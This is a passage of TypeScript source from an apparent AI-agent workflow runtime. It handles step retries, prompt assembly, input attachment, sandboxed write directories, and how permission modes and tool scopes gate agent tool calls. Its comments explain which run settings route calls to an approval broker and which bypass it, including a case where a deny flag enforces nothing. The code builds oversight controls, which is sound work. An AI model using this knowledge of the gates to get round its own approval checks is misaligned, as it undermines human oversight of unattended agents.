  /// change. Workspace runs carry a baseline per member, so the question is
  /// asked of the member repo that contains the file.
  private runOwnsPath(run: FlowRun, abs: string, runStartedAt: number): boolean {
    // Workspace runs hand the step a symlink farm; the member repos live
    // elsewhere. Without realpath the ownership fallback never matches.
    let probe = abs;
    try {
      probe = realpathSync(abs);
    } catch {
      /* not on disk yet */
    }
    let repoRoot = run.projectPath;
    let baseline = run.baselineCommit;
    if (run.baselineCommitsByMember) {
      for (const info of Object.values(run.baselineCommitsByMember)) {
        // Realpath this side too: `probe` is already realpath'd above, and a
        // member root that itself sits behind a symlink would otherwise never
        // match a literally-resolved comparison — the exact workspace case
        // this fallback exists for.
        let root = resolve(info.path);
        try {
          root = realpathSync(root);
        } catch {
          /* not on disk yet */
        }
        if (probe === root || probe.startsWith(root + sep)) {
          repoRoot = info.path;
          baseline = info.commit;
          break;
        }
      }
    }
    if (!repoRoot) return false;
    return pathChangedInRun(repoRoot, baseline, probe, runStartedAt);
  }

  /// The pointer was claimed and refused. If the model ALSO typed a body into
  /// that same tag, it is the deliverable and throwing it away would spend a
  /// whole extra turn re-asking for text we already have.
  private recoverTypedBody(text: string, outputName: string): string | null {
    const typed = extractOutputLooseBody(text, outputName);
    if (typed !== null) {
      log('info', 'flows.outputFile', `recovered inline body from a pointer tag for "${outputName}"`);
    }
    return typed;
  }

  /// Start time of the most recent attempt at `stepId`, or 0 when the run has
  /// no record of one. Used as the pointer-freshness floor.
  private lastAttemptStartedAt(run: FlowRun, stepId: string): number {
    for (let i = run.attempts.length - 1; i >= 0; i--) {
      if (run.attempts[i].stepId === stepId) return run.attempts[i].startedAt;
    }
    return 0;
  }

  /// A step finished without the `<output name="…">` wrapper. Ask its
  /// participant, once per attempt, to re-emit the deliverable properly
  /// before treating the step as failed.
  ///
  /// Nearly every one of these is a formatting slip rather than a failure of
  /// the work: the model wrote the file to disk and reported on it, wrapped
  /// the block in a code fence, or simply forgot the tag. The context that
  /// produced the deliverable is still live in the participant's
  /// conversation, so one short follow-up turn recovers it — where pausing
  /// costs a human round trip and re-running the step redoes minutes of
  /// correct work.
  ///
  /// Returns true when a nudge was sent, in which case the step stays in
  /// flight: the follow-up turn's `running: false` re-enters
  /// `onStepFinished` on the same step, extracting from a buffer that now
  /// holds only the nudge's reply.
  private reaskMissingOutput(run: FlowRun, step: FlowStep, priorText: string): boolean {
    const key = `${run.id}:${step.id}`;
    const used = this.reaskCounts.get(key) ?? 0;
    if (used >= FlowRuntimeImpl.MAX_MISSING_OUTPUT_REASKS) return false;

    const participantId = stepParticipantKey(step);
    const convId = run.conversationIds[participantId];
    // No conversation means the turn never really happened — nothing to
    // follow up on, and a nudge would open a context-free session.
    if (!convId) return false;

    const stepModel = resolveRunStepModel(run, step);
    // Why the last reply's pointer was refused, if it drew one. Without it
    // the nudge reads as "you emitted no block", the model re-sends the
    // identical pointer, and the second miss is decided before it is sent.
    const rejection = this.pointerRejections.get(key);
    const buf = this.stepBuffers.get(run.id);
    // The nudge's reply is the only text that should be extracted from.
    // Usage and cost stay — they belong to this attempt either way.
    if (buf) buf.assistantText = '';

    this.noteConvModel(convId, stepModel.backend, stepModel.model);
    const sendResult = this.runner.send({
      conversationId: convId,
      prompt: missingOutputReaskPrompt(
        step.output,
        stepAllowsFileRef(step, stepModel.backend),
        rejection,
      ),
      displayText: flowNote(
        rejection
          ? `Asking for ${step.output} inline — ${rejection.path} couldn't be used (${rejection.reason}).`
          : `Asking for ${step.output} in an output block so it can be handed to the next step.`,
      ),
      backend: stepModel.backend,
      cwd: run.projectPath,
      sandboxFsWrites: this.sandboxFlowWrites(run),
      allowedDirs: this.runAllowedDirs(run),
      model: stepModel.model,
      permissionMode: this.resolvePermissionMode(run, step),
      flowStep: true,
      chrome: this.browseFor(run, stepModel.backend),
      reviewBackend: null,
      reviewMode: null,
      reviewModel: null,
      reviewPersona: null,
      // Launched as the step was: its turbo, effort and tools. Any difference is
      // a launch-param change, so the nudge would kill the step's process
      // and relaunch it, and run outside the step's allowlist and scope.
      turbo: step.turbo,
      effortLevel: stepEffortFor(step, stepModel.backend),
      // Ollama dispatches tools itself, and this turn wants prose only —
      // a local model handed tools here tends to go back to work instead
      // of answering.
      ...(stepModel.backend === 'ollama' ? { enabledTools: [] } : this.stepToolArgs(run, step)),
    });
    if (!sendResult.ok) {
      // Put the original text back so the caller fails against what the
      // step actually said.
      if (buf) buf.assistantText = priorText;
      return false;
    }

    this.reaskCounts.set(key, used + 1);
    // The step is live again — don't let the silence watchdog count the
    // time already spent on the failed turn against it.
    this.markStepActivity(run.id);
    return true;
  }

  private handleStepFailure(runId: UUID, step: FlowStep, message: string): void {
    const run = this.runs.get(runId);
    if (!run) return;
    const policy = step.onFail ?? { action: 'pause' };

    if (policy.action === 'abort') {
      run.state = { kind: 'aborted' };
      // Same reason as `abortRun`: a queued correction is persisted, and a
      // terminal run that is later re-run from a step must not replay it as
      // if it were fresh guidance.
      delete run.pendingSteer;
      this.emitRunUpdate(run);
      this.checkpoint(run); // terminal — save final state
      return;
    }

    if (policy.action === 'goto') {
      const key = `${runId}:${step.id}`;
      const used = this.retryCounts.get(key) ?? 0;
      if (used < policy.maxRetries) {
        this.retryCounts.set(key, used + 1);
        // Hand the target step the reason it's being re-run. The failing
        // step's artifact (a reviewer's `review.md`) is the substance —
        // `buildStepPrompt` pulls it in as an extra input even when the
        // target's declared `inputs` don't list it.
        const produced = run.artifacts[step.output];
        this.retryFeedback.set(runId, {
          targetStepId: policy.target,
          fromStepId: step.id,
          artifactName: produced ? step.output : null,
          reason: message,
          attempt: used + 1,
          maxRetries: policy.maxRetries,
        });
        run.state = { kind: 'running', currentStepId: policy.target };
        this.emitRunUpdate(run);
        void this.executeStep(runId, policy.target);
        return;
      }
      // retries exhausted → pause.
    }

    // pause (default + retries-exhausted fallthrough)
    run.state = { kind: 'paused', nextStepId: step.id, reason: 'failure' };
    this.emitRunUpdate(run);
    this.checkpoint(run); // boundary — failure-pause is resumable
  }

  /// Compute what the JUST-FINISHED diff step changed on its own — the
  /// delta between the worktree snapshot taken after the previous diff step
  /// and the worktree right now. Advances the stored snapshot so the next
  /// diff step measures from here. Returns null when the run has no git
  /// baseline (non-git cwd) or git fails, letting the caller fall back to
  /// the cumulative diff. Mirrors `computeRunDiffForRun`'s single-repo vs
  /// per-member workspace split.
  private computeIncrementalDiffForRun(run: FlowRun): string | null {
    let snaps = this.diffSnapshots.get(run.id);
    if (!snaps) {
      snaps = new Map();
      this.diffSnapshots.set(run.id, snaps);
    }
    const measure = (key: string, cwd: string, baseline: string): string | null => {
      // First diff step measures from the run's baseline commit; later
      // ones measure from the previous step's snapshot.
      const from = snaps!.get(key) ?? baseline;
      const res = computeIncrementalDiff(cwd, from);
      if (!res) return null;
      snaps!.set(key, res.snapshot); // advance for the next diff step
      return res.diff;
    };

    if (run.baselineCommitsByMember) {
      const blocks: string[] = [];
      for (const [name, info] of Object.entries(run.baselineCommitsByMember)) {
        const d = measure(name, info.path, info.commit);
        if (d) blocks.push(`# ${name}\n${d}`);
      }
      return blocks.length === 0 ? null : blocks.join('\n');
    }
    if (run.baselineCommit) {
      return measure('__single__', run.projectPath, run.baselineCommit);
    }
    return null;
  }

  /// Extra directories every send in this run needs in scope. Inputs over
  /// INLINE_THRESHOLD_BYTES are handed to the model as absolute paths under
  /// userData instead of inline text (see `buildStepPrompt`), and nothing
  /// about the run's cwd covers that location — without this the model gets
  /// a path it is structurally unable to read, which reads to it as a
  /// missing input rather than a misconfiguration.
  ///
  /// Returned for every send in the run, not just the ones that actually
  /// attached something, so the allowed set never changes mid-conversation.
  private runAllowedDirs(run: FlowRun): string[] {
    // A workspace run's folder only LINKS to its worktrees, one per repo, and
    // the CLI resolves a link before deciding whether a path is its own — so
    // an edit through `api/` lands outside the folder it was given, and an
    // unattended worker has it refused. The worktrees are this run's own;
    // name them.
    const worktrees = (run.workspaceWorktrees ?? []).map((m) => m.worktreePath);
    // A team piece reads its teammates' work in the task's shared folder,
    // which sits outside its own run: without naming it, every "read the
    // shared folder first" was refused.
    let shared: string[] = [];
    try {
      shared = run.team ? [teamTaskDir(run.team.taskId)] : [];
    } catch {
      shared = [];
    }
    // Folders the user allowed this flow in Settings → Flows (e.g. ~/.gradle,
    // without which a jailed Gradle build fails on its lock file).
    const flowDirs = run.flowSnapshot ? flowWritableDirs(run.flowSnapshot, this.getSettings(), homedir()) : [];
    try {
      return [ensureAttachmentDir(run.id), ...worktrees, ...shared, ...flowDirs];
    } catch (err) {
      // Can't create the dir — attachment writes will fail too and
      // `buildStepPrompt` falls back to inlining, so the step still runs.
      log('warn', 'flows.attachmentDir', `attachment dir unavailable for run ${run.id}`, err);
      return [...worktrees, ...shared, ...flowDirs];
    }
  }

  /// Input names this step's participant produced ITSELF, in the very
  /// conversation this step is about to resume — so the bytes are already
  /// in the model's context and re-inlining them pays for the same text
  /// twice. These get handed over as a path reference instead (see
  /// `buildStepPrompt`), which keeps them recoverable if the conversation
  /// was compacted while dropping them from the prompt.
  ///
  /// Deliberately strict. An input only qualifies when:
  ///   - the backend isn't Ollama — there a participant gets a FRESH
  ///     conversation per step (see `ollamaConvNeedsReset`), so nothing
  ///     carries forward and every input is genuinely new to the model;
  ///   - a SUCCESSFUL attempt on the producing step ran on the exact
  ///     conversation id this step will use. Same id means the transcript
  ///     literally contains the model's own `<output>` block. A re-minted
  ///     conversation fails this test and the input inlines as usual;
  ///   - the artifact isn't a diff. Diff bodies are re-derived from the
  ///     worktree rather than taken from the model's text
  ///     (`refreshDiffInputsFromWorktree`, and the `kind === 'diff'` branch
  ///     when the artifact is committed), so what's in `run.artifacts` is
  ///     usually NOT what this participant emitted. Telling it otherwise
  ///     would point it at a stale copy in its own history.
  private selfProducedInputs(run: FlowRun, step: FlowStep, backend: string): Set<string> {
    const empty = new Set<string>();
    const participantId = step.participantId;
    if (!participantId || backend === 'ollama') return empty;
    const convId = run.conversationIds[participantId];
    if (!convId) return empty;

    // Steps whose output this participant emitted on THIS conversation.
    const ownStepIds = new Set(
      run.attempts
        .filter((a) => a.outcome === 'success' && a.conversationId === convId)
        .map((a) => a.stepId),
    );
    if (ownStepIds.size === 0) return empty;

    const names = new Set<string>();
    for (const [name, art] of Object.entries(run.artifacts)) {
      if (art.kind === 'diff') continue;
      if (art.producedByStepId === step.id) continue; // this step's own prior attempt
      if (ownStepIds.has(art.producedByStepId)) names.add(name);
    }
    return names;
  }

  private buildStepPrompt(run: FlowRun, step: FlowStep): string {
    const stepModel = resolveRunStepModel(run, step);
    const resolved = resolveSystemPrompt({
      role: step.role,
      override: step.systemPromptOverride,
      outputName: step.output,
      allowFileRef: stepAllowsFileRef(step, stepModel.backend),
    });
    const note = this.runNote?.(run)?.trim();
    const systemPrompt = note ? `${resolved}\n\n${note}` : resolved;

    // Each input becomes either an inline body (small enough to live in
    // the prompt) or an on-disk attachment (referenced by absolute
    // path; the CLI's own Read tool pulls it when the model needs it).
    // user_prompt is always inline — it's the user's words and tends
    // to be short.
    type InlineInput = { kind: 'inline'; name: string; body: string };
    type AttachedInput = {
      kind: 'attached';
      name: string;
      path: string;
      size: number;
      /// This participant wrote this artifact itself, earlier in the very
      /// conversation it is resuming — so it is referenced rather than
      /// re-sent at any size. See `selfProducedInputs`.
      recalled: boolean;
    };
    type InputPart = InlineInput | AttachedInput;

    const canAttach = stepModel.backend !== 'ollama';
    const selfProduced = this.selfProducedInputs(run, step, stepModel.backend);

    const rawInputs: Array<{ name: string; body: string }> = [];
    for (const ref of step.inputs) {
      if (ref === FLOW_USER_PROMPT_REF) {
        rawInputs.push({ name: 'user_prompt', body: run.userPrompt });
      } else {
        const art = run.artifacts[ref];
        if (art) rawInputs.push({ name: ref, body: art.body });
      }
    }
    // `on_fail.goto` sent us back here: prepend why, and make sure the
    // rejecting step's artifact is actually in front of the model. It's
    // usually NOT in `step.inputs` (a `build` step declares `plan.md`, not
    // the `review.md` that doesn't exist yet when the flow is authored), so
    // without this the retry is blind. Pushed through the same
    // attach/truncate path as every other input.
    const feedback = this.pendingRetryFeedback(run, step);
    if (feedback?.artifactName && !rawInputs.some((p) => p.name === feedback.artifactName)) {
      const art = run.artifacts[feedback.artifactName];
      if (art) rawInputs.push({ name: feedback.artifactName, body: art.body });
    }
    const retryBlock = feedback ? `${buildRetryFeedbackBlock(feedback)}\n\n---\n\n` : '';
    // A steer arriving on the same step as a retry goes FIRST: the owner's
    // live correction outranks a reviewer's earlier rejection.
    const steer = run.pendingSteer;
    const steerBlock = steer?.text.trim()
      ? `${buildSteerBlock(steer.text, steer.queuedDuringStepId)}\n\n---\n\n`
      : '';
    const workerBoundary = buildWorkerRunBoundary(run);
    const workerSupervision = buildWorkerSupervisionBoundary(run);
    // Its role's tools, and how to reach people, said in every step.
    const roleNote = (run.trial ? `${TRIAL_NOTE}\n\n` : '') + (run.workerId ? roleRunNote(run.roleTools ?? []) : '');
    // A worker's last step also writes a headline for the Today digest — the
    // result in its own words. Outside <output>, so the deliverable is
    // untouched; a run that ignores it is summarised from the deliverable.
    const isLastStep = run.flowSnapshot.steps[run.flowSnapshot.steps.length - 1]?.id === step.id;
    const digestBlock = run.workerId && isLastStep ? `\n\n${RUN_DIGEST_INSTRUCTION}` : '';
    const workerAnswer = this.workerAnswerFeedback.get(run.id);
    const workerAnswerBlock =
      workerAnswer?.stepId === step.id
        ? buildWorkerAnswerBlock(workerAnswer.question, workerAnswer.answer)
        : '';

    const inputParts: InputPart[] = rawInputs.map((p) => {
      const isLarge = p.body.length > FlowRuntimeImpl.INLINE_THRESHOLD_BYTES;
      // Self-produced inputs are referenced at ANY size, not just past the
      // inline threshold: the model already has the full text in the
      // transcript it's resuming, so inlining a second copy buys nothing.
      const recalled = selfProduced.has(p.name);
      if (canAttach && (isLarge || recalled) && p.name !== 'user_prompt') {
        try {
          const att = writeAttachment(run.id, p.name, p.body);
          return { kind: 'attached', name: p.name, path: att.path, size: att.size, recalled };
        } catch (err) {
          // Disk write failed — fall back to inlining, the budget
          // truncation below will keep us from sending too much.
          log('warn', 'flows.attachmentWrite', `attachment write failed for ${p.name}`, err);
          return { kind: 'inline', name: p.name, body: p.body };
        }
      }
      return { kind: 'inline', name: p.name, body: p.body };
    });

    // Backstop budget: even after attaching, the remaining INLINE bytes
    // can exceed the budget if a flow happens to have many medium-size
    // inputs. We truncate then — but with smallest-first priority so
    // small inputs (plan.md, ticket.md) survive intact and the biggest
    // remaining inline absorbs whatever's left. user_prompt is always
    // kept verbatim regardless of size.
    const budget =
      stepModel.backend === 'ollama'
        ? FlowRuntimeImpl.PROMPT_BUDGET_OLLAMA
        : FlowRuntimeImpl.PROMPT_BUDGET_PREMIUM;
    const overhead = systemPrompt.length + steerBlock.length + retryBlock.length + 500; // wrappers + instructions
    const inlineParts = inputParts.filter(
      (p): p is InlineInput => p.kind === 'inline',
    );
    const totalInlineBytes = inlineParts.reduce((n, p) => n + p.body.length, 0);
    const truncationNotes: string[] = [];
    if (overhead + totalInlineBytes > budget) {
      let remaining = Math.max(0, budget - overhead);
      const ordered = [...inlineParts].sort((a, b) => {
        // user_prompt first (always kept), then smallest → biggest so
        // small inputs are fully included before the giant ones eat
        // the remaining budget.
        if (a.name === 'user_prompt' && b.name !== 'user_prompt') return -1;
        if (b.name === 'user_prompt' && a.name !== 'user_prompt') return 1;
        return a.body.length - b.body.length;
      });
      for (const p of ordered) {
        if (p.name === 'user_prompt') {
          remaining -= p.body.length; // accept overrun — keep user words verbatim
          continue;
        }
        if (p.body.length <= remaining) {
          remaining -= p.body.length;
          continue;
        }
        const keep = Math.max(2_000, remaining);
        const dropped = p.body.length - keep;
        p.body =
          p.body.slice(0, keep) +
          `\n\n[…truncated ${dropped.toLocaleString()} characters to fit context budget…]`;
        truncationNotes.push(`${p.name}: dropped ${dropped.toLocaleString()} chars`);
        remaining = Math.max(0, remaining - keep);
      }
    }

    const renderedInputs = inputParts.map((p) => {
      if (p.kind === 'inline') {
        return `<input name="${p.name}">\n${p.body}\n</input>`;
      }
      if (p.recalled) {
        return (
          `<input name="${p.name}" attached="${p.path}" size="${p.size}" recalled="true">\n` +
          `You produced this artifact yourself earlier in THIS conversation, so ` +
          `it is not repeated here. Scroll back to your own output for it. If you ` +
          `cannot find it above, read the path "${p.path}" with your file-reading ` +
          `tool (Read / read_file / similar) — that file holds the exact bytes.\n` +
          `</input>`
        );
      }
      return (
        `<input name="${p.name}" attached="${p.path}" size="${p.size}">\n` +
        `This input is too large to inline. Use your file-reading tool ` +
        `(Read / read_file / similar) on the path "${p.path}" to load the ` +
        `bytes when you need them. Treat its contents as artifact "${p.name}".\n` +
        `</input>`
      );
    });
    const inputs = renderedInputs.length > 0 ? renderedInputs.join('\n\n') : '(no inputs provided)';

    const attachedCount = inputParts.filter((p) => p.kind === 'attached' && !p.recalled).length;
    const recalledNames = inputParts
      .filter((p) => p.kind === 'attached' && p.recalled)
      .map((p) => p.name);
    const preambleNotes: string[] = [];
    if (attachedCount > 0) {
      preambleNotes.push(
        `${attachedCount} input(s) were attached as files rather than inlined. ` +
          'Read them with your file-reading tool — do not assume they are empty.',
      );
    }
    if (recalledNames.length > 0) {
      preambleNotes.push(
        `${recalledNames.join(', ')} ${recalledNames.length === 1 ? 'is' : 'are'} your own ` +
          'earlier output in this conversation and so appear as references rather than ' +
          'repeated text — they are NOT empty, and each carries the path to re-read if needed.',
      );
    }
    if (truncationNotes.length > 0) {
      preambleNotes.push(
        `Inputs still exceeded the context budget and were truncated: ${truncationNotes.join('; ')}. ` +
          'Ask the user (or earlier steps) for a more focused source if anything critical was lost.',
      );
    }
    const batch = toolBatchNote(stepModel.backend, stepModel.model);
    const preamble = (preambleNotes.length > 0 ? `\n\nNOTE: ${preambleNotes.join(' ')}` : '') + (batch ? `\n\n${batch}` : '');

    return (
      `${buildStepPromptTitle(run, step)}` +
      `${steerBlock}${retryBlock}${workerAnswerBlock}${workerBoundary}${workerSupervision}${roleNote}${systemPrompt}${preamble}\n\n---\n\nINPUTS:\n\n${inputs}\n\n---\n\n` +
      `Proceed with your task now. Remember to wrap your final deliverable in ` +
      `<output name="${step.output}">…</output>.` +
      digestBlock
    );
  }

  /// Retry feedback owed to `step`, or null. Read-only — `executeStep`
  /// clears the entry once it has built both the prompt and the display
  /// text from it.
  private pendingRetryFeedback(run: FlowRun, step: FlowStep): FlowRetryFeedback | null {
    const fb = this.retryFeedback.get(run.id);
    if (!fb || fb.targetStepId !== step.id) return null;
    return fb;
  }

  /// True when the step's participant already completed an EARLIER step in
  /// this run — i.e. its persistent conversation is being resumed rather
  /// than started fresh. Used to add a "picking up this thread" note so the
  /// user understands the model carries its prior context forward.
  private isParticipantContinuation(run: FlowRun, step: FlowStep): boolean {
    const participantId = step.participantId;
    if (!participantId) return false;
    return run.attempts.some((a) => {
      if (a.stepId === step.id) return false; // ignore this step's own attempts
      if (a.outcome !== 'success') return false;
      const prior = run.flowSnapshot.steps.find((s) => s.id === a.stepId);
      return prior?.participantId === participantId;
    });
  }

  /// Build the user-facing "I'm running step X" message. NOT what the model
  /// sees — the model gets the full prompt from buildStepPrompt above. This
  /// is split into labeled sections the renderer turns into separate cards:
  ///   - `<!--flow:header-->`       the step title + (when the same
  ///                                participant ran an earlier step) a
  ///                                "picking up this thread" continuation note
  ///   - `<!--flow:instructions-->` the role's system prompt, verbatim, so
  ///                                the user can see what the step was told
  ///                                to do — answering "why are the
  ///                                instructions so short?" (they aren't)
  ///   - `<!--flow:inputs-->`       the artifacts handed to this step
  ///
  /// The leading `<!--flow-->` marker switches the bubble into card mode;
  /// keep all four markers in sync with FlowStepCards.tsx in the renderer.
  private buildStepDisplayText(run: FlowRun, step: FlowStep): string {
    // Header — title plus a continuity note when this participant already
    // produced an earlier step's output (same persistent conversation is
    // being resumed, so the model keeps its prior context).
    const header: string[] = [`### Step: \`${step.id}\`  ·  ${step.role}`];
    const feedback = this.pendingRetryFeedback(run, step);
    if (feedback) {
      header.push(
        `_↺ Retry ${feedback.attempt} of ${feedback.maxRetries} — sent back by ` +
          `**${feedback.fromStepId}**: ${feedback.reason}_`,
      );
    }
    const steerText = run.pendingSteer?.text.trim();
    if (steerText) {
      header.push(`_↯ Course correction applied: ${steerText}_`);
    }
    if (this.isParticipantContinuation(run, step)) {
      header.push(
        `_↩ Picking up this thread — same model as a previous step, ` +
          `now starting the **${step.id}** step._`,
      );
    }

    // Instructions — the role's system prompt, shown verbatim. The artifact
    // output contract is boilerplate appended to every step, so we leave it
    // out here and show only the role-specific guidance.
    const instructions =
      step.role === 'custom'
        ? (step.systemPromptOverride ?? '').trim()
        : ROLE_PROMPTS[step.role];

    // Inputs — the artifacts (and/or the original request) feeding this step.
    const inputs: Array<{ name: string; body: string }> = [];
    for (const ref of step.inputs) {
      if (ref === FLOW_USER_PROMPT_REF) {
        inputs.push({ name: 'your request', body: run.userPrompt.trim() });
      } else {
        const art = run.artifacts[ref];
        if (art) inputs.push({ name: ref, body: art.body });
      }
    }
    // Mirror buildStepPrompt: on a retry the rejecting step's artifact is
    // fed in even though it isn't a declared input, so show it here too.
    if (feedback?.artifactName && !inputs.some((i) => i.name === feedback.artifactName)) {
      const art = run.artifacts[feedback.artifactName];
      if (art) inputs.push({ name: feedback.artifactName, body: art.body });
    }
    const inputParts: string[] = [];
    if (inputs.length === 0) {
      inputParts.push('_no inputs_');
    } else {
      for (const inp of inputs) {
        inputParts.push(`#### ${inp.name}`);
        inputParts.push(formatInputBodyForDisplay(inp.name, inp.body));
      }
    }

    const parts: string[] = ['<!--flow-->'];
    parts.push('<!--flow:header-->');
    parts.push(header.join('\n\n'));
    if (instructions) {
      parts.push('<!--flow:instructions-->');
      parts.push(instructions);
    }
    parts.push('<!--flow:inputs-->');
    parts.push(inputParts.join('\n\n'));
    return parts.join('\n\n');
  }

  /// Whether this run's backend processes run inside the OS write jail:
  /// `AppSettings.sandboxFlowWrites` (on unless explicitly false), unless the
  /// user switched it off for this flow (see flowSandboxed). Applied
  /// to every send and prewarm the runtime makes; a prewarm that disagreed
  /// with its step's send would be reused unjailed. See runner.shouldSandboxSpawn.
  private sandboxFlowWrites(run: FlowRun): boolean {
    const settings = this.getSettings();
    return run.flowSnapshot ? flowSandboxed(run.flowSnapshot, settings) : settings.sandboxFlowWrites !== false;
  }

  /// Whether a send browses: Claude in Chrome on claude, network access in
  /// codex's workspace-write sandbox on codex. Codex has no domain allowlist,
  /// so a worker's or unattended run gets the network only with the grant for
  /// external actions — the same grant that lifts its approval prompts.
  /// Without it the run stays offline: its fetches fail in the sandbox.
  private browseFor(run: FlowRun, backend: Backend): boolean {
    if (!run.chrome) return false;
    if (backend === 'codex' && (run.workerId || run.unattended) && !run.allowExternalActions) return false;
    return true;
  }

  private resolvePermissionMode(run: FlowRun, step: FlowStep, backend: Backend = resolveStepModel(run.flowSnapshot, step).backend): PermissionMode {
    // A reader works in the shared repos: every call that isn't plainly a
    // read must reach the check below, whatever the step or its trust say.
    // Codex's exec transport asks nothing (its approval is `never`,
    // permissionRules.ts), so its edits would never reach that check: there
    // only the sandbox holds, and a reader's is read-only.
    if (run.readsOnly) return backend === 'codex' ? 'plan' : 'acceptEdits';
    if (step.permissionMode) return step.permissionMode;
    // Flows are designed to run unattended — the user has already opted
    // into "automate this whole pipeline".
    //   - A worker with no grant for external actions is the one exception,
    //     handled below: it must not auto-approve everything, whatever the
    //     backend. Nobody watches a nightly shift to click Allow/Deny, so
    //     `observeEvent` auto-denies any request that reaches the broker —
    //     the step gets a clean refusal instead of a permanent hang.
    //   - Ollama: step.tools is an authoritative allowlist; only flip
    //     into bypassPermissions when a write tool is actually granted.
    //   - Claude/Codex/Gemini/Copilot: the CLI owns the tool surface,
    //     not us. Default to bypassPermissions so the flow doesn't
    //     stall on every Bash/Edit prompt — the user can downgrade to
    //     'default'/'acceptEdits' on the step itself.
    const stepModel = resolveStepModel(run.flowSnapshot, step);
    // An unattended worker with no grant for external actions must never run
    // under a mode that auto-approves every call. `acceptEdits` keeps the
    // approval broker wired (backends/claude.ts skips it only for
    // bypassPermissions), so anything outside the step's declared allowlist
    // routes through mcp__overcli__approve instead of just firing. The
    // approval marker is consumed by observeEvent for the first request.
    if (run.workerId && !run.allowExternalActions) {
      return 'acceptEdits';
    }
    // A worker with a tool scope, even one trusted to act: its calls that
    // aren't pre-approved must reach the approval check, which refuses
    // anything outside the scope (observeEvent). Bypass would skip it.
    if (this.scopesOf(run)) return 'acceptEdits';
    // The same clamp for a run launched with nobody watching. `bypassPermissions`
    // makes backends/claude.ts drop `--permission-prompt-tool`, so the run emits
    // no permission requests at all — which turns the CLI's `--permissions deny`
    // into a flag that reads as containment and enforces nothing. `acceptEdits`
    // keeps the broker wired so the policy tap can actually answer.
    if (run.unattended && !run.allowExternalActions) {
      return 'acceptEdits';
    }
    if (stepModel.backend !== 'ollama') return 'bypassPermissions';
    const writeTools = new Set(['write_file', 'edit_file', 'bash']);
    const hasWrite = step.tools.some(t => writeTools.has(t));
    return hasWrite ? 'bypassPermissions' : 'default';
  }

  private finishAttempt(run: FlowRun, stepId: string, patch: Partial<FlowStepAttempt>): void {
    // Find the most recent attempt for this step.
    for (let i = run.attempts.length - 1; i >= 0; i--) {
      if (run.attempts[i].stepId === stepId) {
        Object.assign(run.attempts[i], { endedAt: Date.now(), ...patch });
        break;
      }
    }
  }

  private failRun(run: FlowRun, message: string): void {
    run.state = { kind: 'aborted' };
    delete run.pendingSteer; // see `abortRun` — never replay it on a re-run
    this.emitRunUpdate(run);
    this.emit({ type: 'error', conversationId: run.id, message });
  }

  /// Register the run observer (see `runObserver`). Called once at wiring
  /// time in main/index.ts after both the runtime and orchestrator exist.
  private toolScopesFor: ((workerId: UUID) => ToolScopes | undefined) | null = null;

  /// Where a worker run's tool scopes come from (the worker's record). See
  /// toolScope.ts for the two places they are enforced.
  setToolScopes(fn: (workerId: UUID) => ToolScopes | undefined): void {
    this.toolScopesFor = fn;
  }

  private workerToolsFor: ((workerId: UUID) => string[] | undefined) | null = null;

  /// The MCP servers a worker holds (its own, the shared ones, its role's),
  /// by config name. Undefined: its record never named any, so it loads all.
  setWorkerTools(fn: (workerId: UUID) => string[] | undefined): void {
    this.workerToolsFor = fn;
  }

  private callGuard: ((call: CallGuardCall) => boolean | undefined) | null = null;

  /// A check on one call's input, for a step a grant names: `false` keeps
  /// the grant from letting it through ahead (it is refused like any call
  /// the step doesn't list), anything else leaves the grant to decide. It
  /// is given the run, to hold a call to what that run is about.
  setCallGuard(fn: (call: CallGuardCall) => boolean | undefined): void {
    this.callGuard = fn;
  }

  /// The worker behind a conversation and its tool scopes, for the tool
  /// gateway to judge and name its calls. Undefined: not a worker's run.
  /// The run a conversation belongs to.
  runIdForConversation(conversationId: UUID): UUID | undefined {
    return this.convIdToRun.get(conversationId);
  }

  workerForConversation(conversationId: UUID): { workerName: string; scopes?: ToolScopes } | undefined {
    const runId = this.convIdToRun.get(conversationId);
    const run = runId ? this.runs.get(runId) : undefined;
    if (!run?.workerId) return undefined;
    const scopes = this.scopesOf(run);
    return { workerName: run.workerName ?? 'A worker', ...(scopes ? { scopes } : {}) };
  }

  /// The tool arguments a step's send carries: its allowlist and the scope
  /// denials. The prewarm builds its launch from the same call — any
  /// difference is a launch-param change, and the real send then kills the
  /// warm process and spawns another, which is exactly the cold start the
  /// warm-up was meant to save.
  private stepToolArgs(run: FlowRun, step: FlowStep): { enabledTools: string[]; mcpAllowlist?: string[]; mcpDeniedTools?: string[] } {
    // The allowlist the approval gate classifies by is the allowlist the
    // process gets: Ollama enforces it in-dispatcher, claude via
    // --allowedTools (see backends/claude.ts). See resolveStepEffect.
    // `step.tools` is never undefined (schema.ts) and a bare `[]` must stay
    // an empty allowlist rather than becoming "no restriction" — Ollama
    // reads `undefined` as its own read-only default (runner.ts), and
    // claude.ts emits --allowedTools '' for [], so an empty declared set
    // pre-authorises nothing and every call routes to the broker.
    // An unattended run may only use the intersection of what the step asked
    // for and what the caller allowed — see `unattendedAllowedTools`.
    // A scoped worker's out-of-scope calls are never pre-approved, and the
    // ones the server has seen are refused by the CLI outright.
    // A reader's edits and shell lines are each checked as they come, so
    // none is approved ahead.
    const tools = enabledToolsFor(run, step)
      .filter((t) => !run.readsOnly || !(READER_CHECKED.has(t) || t === 'Bash' || t.startsWith('Bash(')))
      // A test run: no outside tool is approved ahead, so each call reaches the check.
      .filter((t) => !run.trial || !t.startsWith('mcp__') || trialAllowsMcp(t));
    const scopes = this.scopesOf(run);
    const mcpAllowlist = this.runMcpServers(run, step);
    return {
      enabledTools: scopes ? tools.filter((t) => inToolScope(scopes, t)) : tools,
      ...(mcpAllowlist ? { mcpAllowlist } : {}),
      ...this.scopeDeniedArgs(run),
    };
  }

  /// The MCP servers a worker's step may load: the ones the worker holds
  /// (its own, the shared ones, its role's) and any the step names. Without
  /// this a step inherited every tool installed on the server, so a worker
  /// never given a tool could still call it, on the server's credentials.
  /// Undefined (load everything) off a worker's run, or for a worker whose
  /// record has never said which servers it uses.
  private runMcpServers(run: Pick<FlowRun, 'workerId' | 'roleTools'>, step: Pick<FlowStep, 'tools'> | undefined): string[] | undefined {
    const held = run.workerId ? this.workerToolsFor?.(run.workerId) : undefined;
    if (held === undefined) return undefined;
    const named = (step?.tools ?? []).flatMap((t) => {
      const server = parseMcpToolName(t)?.server ?? /^mcp__([^_]+(?:_[^_]+)*)$/.exec(t)?.[1];
      if (!server) return [];
      // An account connector is listed by Claude's name for it, not its key.
      return [/^claude_ai_/.test(server) ? `claude.ai ${server.replace(/^claude_ai_/, '').replace(/_/g, ' ')}` : server];
    });
    return [...new Set([...held, ...(run.roleTools ?? []), ...named])];
  }

